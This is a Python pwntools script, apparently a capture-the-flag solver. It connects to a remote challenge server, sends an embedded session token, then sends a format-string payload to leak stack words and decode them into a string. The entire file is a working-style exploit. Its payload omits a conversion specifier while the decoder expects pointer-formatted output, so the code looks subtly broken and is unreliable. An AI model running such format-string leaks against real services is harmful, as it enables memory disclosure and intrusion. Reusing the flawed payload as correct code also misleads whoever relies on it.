from pwn import *
import binascii

# Cài đặt thông tin kết nối
host = 'gateway.sanchoi.iahn.hanoi.vn'
port = 30037
token = 'eyJleHAiOjE3NzU4NzM1MjIsInJvdXRlIjoidGVhbS0xMC0zLXB3bmZvcm1hdHN0cmluZy0xNzc1ODcxNzE1In0.H2HOwJ2CqX9Sjra7WNqhQifNBTLwhFL9iwlV6UdXWJM'

def get_session():
    r = remote(host, port)
    r.sendline(token.encode())
    return r

def hex_to_string(hex_val):
    if hex_val == '(nil)' or hex_val == '0x0':
        return ''
    try:
        h = hex_val.replace('0x', '')
        if len(h) % 2 != 0: h = '0' + h
        # decode 8 bytes hex thành LE string
        b = bytes.fromhex(h)[::-1]
        decoded = ''
        for byte in b:
            if 32 <= byte <= 126:
                decoded += chr(byte)
        return decoded
    except:
        return ''

def exploit():
    r = get_session()
    # Nhập query sau khi kết nối
    # Đợi input text hiển thị
    r.recvuntil(b'Diagnostic Query):')
    
    # Payload để leak từ offset 8 đến 25
    payload = ' '.join(['%{0}'.format(i) for i in range(8, 25)])
    r.sendline(payload.encode())
    
    r.recvuntil(b'Vibe_Core:\n')
    line = r.recvline().decode().strip()
    r.close()
    
    print('Raw leak: ' + line)
    
    parts = line.split()
    decoded_string = ''
    for p in parts:
        decoded_string += hex_to_string(p)
    
    print('Decoded: ' + decoded_string)

if __name__ == '__main__':
    exploit()
